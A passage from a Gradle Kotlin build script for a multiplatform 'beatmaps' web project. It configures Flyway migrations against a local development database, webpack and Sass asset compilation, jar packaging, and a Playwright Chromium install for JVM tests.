                optIn("kotlin.js.ExperimentalJsExport")
                optIn("kotlin.time.ExperimentalTime")
                optIn("kotlinx.serialization.ExperimentalSerializationApi")
                optIn("kotlin.io.encoding.ExperimentalEncodingApi")
            }
            dependencies {
                implementation(project(":admin"))
                implementation(project(":testplay"))
                implementation(project(":playlists"))
                implementation(project(":user"))

                implementation(devNpm("webpack-bundle-analyzer", "4.6.1"))
                implementation(devNpm("magic-comments-loader", "2.1.4"))
            }
        }
        val jsTest by getting {
            dependencies {
                implementation(kotlin("test-js"))
            }
        }
    }
}

flyway {
    url = "jdbc:postgresql://localhost:5432/beatmaps"
    user = "beatmaps"
    password = "insecure-password"
    val locs = mutableListOf("filesystem:$projectDir/src/commonMain/resources/db/migration")
    if (System.getenv("BUILD_NUMBER") == null) {
        // If running locally add test data
        locs.add("filesystem:$projectDir/src/commonMain/resources/db/test")
    }
    locations = locs.toTypedArray()
}

val webpack = tasks.getByName<KotlinWebpack>("jsBrowserProductionWebpack") {
    sourceMaps = true
    outputDirectory.set(layout.buildDirectory.file("processedResources/jvm/main/assets").get().asFile)
    if (System.getenv("BUILD_NUMBER") == null) {
        mode = org.jetbrains.kotlin.gradle.targets.js.webpack.KotlinWebpackConfig.Mode.DEVELOPMENT
    }
}

val sass = tasks.getByName<CompileSass>("compileSass") {
    dependsOn(tasks.getByName("kotlinNpmInstall"), webpack)

    outputDir = layout.buildDirectory.file("processedResources/jvm/main/assets").get().asFile
    setSourceDir(file("$projectDir/src/jvmMain/sass"))
    loadPath(layout.buildDirectory.file("js/node_modules").get().asFile)

    style = compressed
}

tasks.getByName<Task>("jvmProcessResources") {
    dependsOn(sass)
}

tasks.withType<AbstractCopyTask> {
    duplicatesStrategy = DuplicatesStrategy.EXCLUDE
}

tasks.withType<AbstractArchiveTask> {
    isPreserveFileTimestamps = true
}

val jvmJar = tasks.getByName<Jar>("jvmJar") {
    dependsOn(webpack, sass)

    from(webpack.outputDirectory.get())
    listOf(webpack.mainOutputFileName.get(), webpack.mainOutputFileName.get() + ".map", "modules.js", "modules.js.map").forEach {
        from(File(webpack.outputDirectory.get().asFile, it))
    }
}

val browsers = tasks.register<JavaExec>("installPlaywrightBrowsers") {
    mainClass.set("com.microsoft.playwright.CLI")
    classpath(sourceSets.named("jvmTest").get().runtimeClasspath)
    args = listOf("install", "chromium")
}

tasks.getByName<Test>("jvmTest") {
    dependsOn(webpack, sass, browsers)
    environment("PLAYWRIGHT_SKIP_BROWSER_DOWNLOAD", "1")
}

tasks.getByName<JavaExec>("runJvm") {
    dependsOn(jvmJar)
    classpath(jvmJar)
}
